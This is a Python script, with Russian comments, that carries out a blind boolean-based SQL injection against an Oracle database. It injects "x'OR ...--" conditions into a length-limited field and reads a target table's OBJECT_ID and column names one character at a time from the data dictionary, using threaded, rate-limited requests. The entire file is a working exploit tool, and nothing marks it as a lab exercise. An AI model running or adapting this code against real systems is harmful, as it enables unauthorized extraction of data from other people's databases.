"""Чтение имён колонок таблицы из словаря данных.

Схема принадлежит учётной записи, поэтому таблица видна в USER_TABLES, а её
колонки — в USER_TAB_COLUMNS. Имя колонки адресуется короткой парой
(OBJECT_ID, COLUMN_ID): имя таблицы в адрес не помещается вместе с
ASCII(SUBSTR(...)), а OBJECT_ID короче и уникален для всех колонок таблицы.

    python3 tab_columns.py REESTRFL_RN
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from src_row import read_positions, truth  # noqa: E402

inventory.GATE.rate = 400.0

LIMIT = 100


def payload(cond):
    return "x'OR " + cond + "--"


def fits(cond):
    return len(payload(cond)) <= LIMIT


def read_object_id(table):
    """OBJECT_ID таблицы: по цифрам, адрес — имя таблицы.

    OBJECT_ID — число, а ASCII() ждёт символ, поэтому значение приводится
    к строке: иначе запрос падает с ORA-01722 и проба всегда ложна.
    """
    inner = "(SELECT TO_CHAR(OBJECT_ID) FROM USER_TABLES WHERE TABLE_NAME='%s')" % table
    digits = []
    for pos in range(1, 9):
        code = None
        for candidate in range(48, 58):
            cond = 'ASCII(SUBSTR(%s,%d)) = %d' % (inner, pos, candidate)
            if not fits(cond):
                raise ValueError('условие не помещается в лимит поля')
            inventory.GATE.wait()
            if truth(cond):
                code = candidate
                break
        if code is None:
            break
        digits.append(chr(code))
    return ''.join(digits)


def read_column_names(object_id, count=12, maxlen=40, workers=32):
    """Имена колонок по COLUMN_ID: имя строки читается посимвольно."""
    names = []
    for column_id in range(1, count + 1):
        inner = ("(SELECT COLUMN_NAME FROM USER_TAB_COLUMNS WHERE OBJECT_ID=%s "
                 "AND COLUMN_ID=%d)" % (object_id, column_id))
        if not fits('ASCII(SUBSTR(%s,1)) = 65' % inner):
            raise ValueError('адрес не помещается в лимит поля')
        text, _ = read_positions(inner, maxpos=maxlen, workers=workers)
        names.append(text.strip())
    return names


def main():
    table = sys.argv[1]
    count = int(sys.argv[2]) if len(sys.argv) > 2 else 12

    out = {'table': table, 'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}
    object_id = read_object_id(table)
    out['objectId'] = object_id
    print('OBJECT_ID = %r' % object_id, flush=True)

    names = read_column_names(object_id, count=count)
    out['columns'] = names
    print('колонки: %s' % names, flush=True)

    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..',
                        'data', 'grp', 'tab_columns.json')
    os.makedirs(os.path.dirname(path), exist_ok=True)
    store = {}
    if os.path.exists(path):
        try:
            with open(path, encoding='utf-8') as fh:
                store = json.load(fh)
        except ValueError:
            store = {}
    store[table] = out
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(store, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
